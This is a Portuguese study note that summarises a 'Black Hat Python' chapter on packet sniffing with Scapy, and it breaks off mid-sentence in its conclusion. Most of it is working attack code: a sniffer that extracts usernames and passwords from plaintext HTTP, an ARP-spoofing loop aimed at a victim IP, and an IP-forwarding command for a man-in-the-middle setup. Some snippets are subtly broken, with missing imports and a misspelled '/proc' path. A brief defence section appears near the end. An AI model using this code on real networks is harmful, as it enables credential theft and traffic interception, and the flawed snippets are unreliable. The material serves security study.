---
tipo: referência
notion_id: 1c3b843c69aa8112a03ee253e41e9c96
fonte_url: https://app.notion.com/p/1c3b843c69aa8112a03ee253e41e9c96
titulo_original: Capítulo 9 - Espionagem de Rede com Scapy
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- Black Hat Python
- Capítulos
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:46:52.322Z'
tags:
- area/programacao-e-automacao
- tipo/referencia
- origem/gds-defence
- estudo/capitulo
- tema/linguagens-e-algoritmos
- tecnologia/python
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/Black Hat Python/Capítulos/Capítulo 9 - Espionagem de Rede com Scapy 1c3b843c69aa8112a03ee253e41e9c96.md
cobertura_conteudo: completa
responsavel: gds_area_04
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
areas_de_origem:
- 02 - Redes e telecomunicações
papel_estudo: capitulo
obra: Black Hat Python
capitulo: 9
areas_relacionadas:
- area/redes-e-telecomunicacoes
ordem_leitura: 18
---
# 09 - Espionagem de Rede com Scapy

[[04 - Programação e automação/Livros/Black Hat Python/00 - Índice - Black Hat Python|Black Hat Python]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/08 - Criando um Backdoor para Windows|← Anterior]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/10 - Elevação de Privilégios no Windows|Próximo →]]

Capítulo: 9
Tópico: Sniffing

# **Capítulo 9: Espionagem de Rede com Scapy**

O sniffing de pacotes é uma técnica usada para capturar e analisar o tráfego de rede. Quando utilizado de forma legítima, pode ser uma poderosa ferramenta de diagnóstico e monitoramento. No entanto, em mãos erradas, também pode ser utilizado para roubar credenciais e informações sensíveis de outros usuários na mesma rede. Neste capítulo, vamos aprender a usar a biblioteca *Scapy* para capturar pacotes de rede, filtrar dados importantes e até mesmo realizar ataques do tipo *man-in-the-middle* (MITM).

## **Objetivos deste capítulo:**

- Capturar pacotes de rede com *Scapy*.
- Filtrar pacotes específicos e extrair informações úteis.
- Implementar um ataque MITM básico para interceptar credenciais.

## **Configuração do Ambiente**

Antes de começarmos, precisamos garantir que o *Scapy* esteja instalado e funcionando corretamente em nosso ambiente. Para instalar o *Scapy* em uma distribuição Linux (como o Kali Linux), use o seguinte comando:

```bash
pip install scapy
```

A primeira tarefa é configurar o *Scapy* para capturar pacotes de rede. O *Scapy* permite capturar pacotes de qualquer interface de rede, e podemos usar a função `sniff()` para isso. Vamos começar capturando pacotes sem aplicar qualquer filtro:

```python
from scapy.all import sniff

def packet_callback(packet):
    print(packet.show())

# Captura 10 pacotes
sniff(prn=packet_callback, count=10)
```

Neste código:

- `sniff()` captura 10 pacotes da interface de rede padrão e os envia para a função `packet_callback()`.
- `packet.show()` exibe detalhes sobre o pacote capturado.

Este é um exemplo básico que pode ser expandido para capturar e analisar pacotes em tempo real. No entanto, capturar todos os pacotes pode gerar muito tráfego desnecessário, então vamos aplicar alguns filtros para capturar apenas o tráfego relevante.

## **Filtrando Pacotes com Scapy**

O *Scapy* permite que você aplique filtros para capturar apenas pacotes de interesse. Por exemplo, podemos capturar apenas pacotes HTTP que contenham informações de login ou capturar pacotes ICMP (ping). Aqui está um exemplo de como capturar apenas pacotes HTTP que utilizam o protocolo TCP na porta 80:

```python
from scapy.all import sniff

def packet_callback(packet):
    if packet.haslayer(TCP) and packet.haslayer(Raw):
        if packet[TCP].dport == 80:
            print(packet.show())

# Captura pacotes TCP na porta 80 (HTTP)
sniff(filter="tcp port 80", prn=packet_callback, store=0)
```

Neste exemplo:

- Usamos o filtro `tcp port 80` para capturar apenas pacotes TCP na porta 80, que normalmente é utilizada para tráfego HTTP.
- Verificamos se o pacote tem as camadas TCP e Raw (`packet.haslayer(TCP)` e `packet.haslayer(Raw)`), para garantir que estamos lidando com pacotes que contêm dados.

## **Capturando Credenciais de Login**

Uma aplicação comum do sniffing é capturar credenciais de login transmitidas em texto claro. Muitos protocolos de rede antigos, como HTTP, FTP e Telnet, enviam senhas sem criptografia, tornando-os alvos fáceis para sniffing. Vamos expandir o exemplo anterior para capturar informações de login enviadas via HTTP.

Aqui está o código que captura credenciais de login transmitidas via HTTP em formulários de login:

```python
from scapy.all import sniff
import re

def packet_callback(packet):
    if packet.haslayer(TCP) and packet.haslayer(Raw):
        if packet[TCP].dport == 80:
            payload = packet[Raw].load.decode(errors="ignore")
            # Procura por padrões comuns de login em HTTP
            user = re.findall(r"(?i)username=[^&]*", payload)
            password = re.findall(r"(?i)password=[^&]*", payload)

            if user and password:
                print(f"[+] Credenciais capturadas: {user}, {password}")

# Captura pacotes HTTP
sniff(filter="tcp port 80", prn=packet_callback, store=0)
```

Neste exemplo:

- Usamos expressões regulares para procurar parâmetros comuns em formulários de login (`username` e `password`) no conteúdo do pacote.
- Se encontrarmos correspondências, imprimimos as credenciais capturadas.

## **Ataques Man-in-the-Middle (MITM)**

Uma técnica poderosa para capturar dados de forma mais eficiente é o ataque *man-in-the-middle* (MITM), onde o invasor se posiciona entre a vítima e o destino pretendido, interceptando ou modificando o tráfego. Uma maneira de realizar um MITM é utilizando o ataque ARP Spoofing, que engana a vítima fazendo-a acreditar que o invasor é o gateway de rede.

## **Implementando ARP Spoofing**

O protocolo ARP (Address Resolution Protocol) é responsável por mapear endereços IP para endereços MAC dentro de uma rede local. No ARP Spoofing, o invasor envia respostas ARP falsificadas, associando seu endereço MAC ao endereço IP do gateway, redirecionando todo o tráfego da vítima através da máquina do atacante.

Aqui está o código básico para realizar um ataque de ARP Spoofing:

```python
from scapy.all import ARP, Ether, send
import time

def arp_spoof(target_ip, spoof_ip):
    packet = ARP(op=2, pdst=target_ip, hwdst="ff:ff:ff:ff:ff:ff", psrc=spoof_ip)
    send(packet, verbose=0)

# Substitua os IPs da vítima e do gateway
target_ip = "192.168.1.100"  # IP da vítima
gateway_ip = "192.168.1.1"   # IP do gateway (roteador)

while True:
    arp_spoof(target_ip, gateway_ip)
    time.sleep(2)
```

Neste código:

- Criamos um pacote ARP com o campo `op=2`, que indica uma resposta ARP.
- Substituímos o endereço MAC de destino com `ff:ff:ff:ff:ff:ff`, que é o endereço de broadcast.
- O pacote é enviado a cada 2 segundos para garantir que o ataque continue redirecionando o tráfego da vítima.

## **Encaminhamento de Pacotes**

Para garantir que a vítima continue a navegar na Internet enquanto o ataque MITM está em andamento, devemos habilitar o encaminhamento de pacotes na máquina do atacante. Isso redireciona o tráfego da vítima para o destino pretendido após interceptá-lo. No Linux, isso pode ser feito com o seguinte comando:

```bash
echo 1 > /proc/sys/net/ipv4/ip_forwar
```

Com o encaminhamento de pacotes ativado, o atacante pode agora interceptar o tráfego da vítima, modificá-lo ou apenas monitorá-lo.

## **Capturando Dados de Pacotes Interceptados**

Agora que configuramos o ataque MITM, podemos capturar e analisar o tráfego de rede da vítima. Um exemplo seria capturar pacotes HTTP e extrair dados úteis, como informações de login, conforme mostrado anteriormente.

Aqui está um exemplo expandido que realiza o ataque MITM e captura pacotes de login HTTP:

```python
from scapy.all import sniff
import re

def packet_callback(packet):
    if packet.haslayer(TCP) and packet.haslayer(Raw):
        if packet[TCP].dport == 80:
            payload = packet[Raw].load.decode(errors="ignore")
            # Procura por credenciais de login
            user = re.findall(r"(?i)username=[^&]*", payload)
            password = re.findall(r"(?i)password=[^&]*", payload)

            if user and password:
                print(f"[+] Credenciais capturadas: {user}, {password}")

# Captura pacotes na rede MITM
sniff(filter="tcp port 80", prn=packet_callback, store=0)
```

## **Protegendo-se de Sniffers**

Para defender-se contra ataques de sniffing e MITM, algumas boas práticas incluem:

- **Usar criptografia**: O tráfego criptografado com HTTPS (SSL/TLS) é imune ao sniffing de pacotes em texto claro. Sites que utilizam HTTPS protegem credenciais de login e outras informações sensíveis contra sniffers.
- **Verificar certificados HTTPS**: Em um ataque MITM, o atacante pode tentar usar um certificado SSL falso. Certifique-se de que o certificado HTTPS é legítimo e corresponde ao site que você está acessando.
- **Monitorar a rede**: Ferramentas de monitoramento de rede podem detectar comportamentos suspeitos, como ARP Spoofing ou outros ataques MITM.

### **Conclusão**

Neste capítulo, aprendemos como usar o *Scapy* para capturar pacotes de rede, filtrar dados específicos e realizar ataques MITM com ARP Spoofing. Essas técnicas
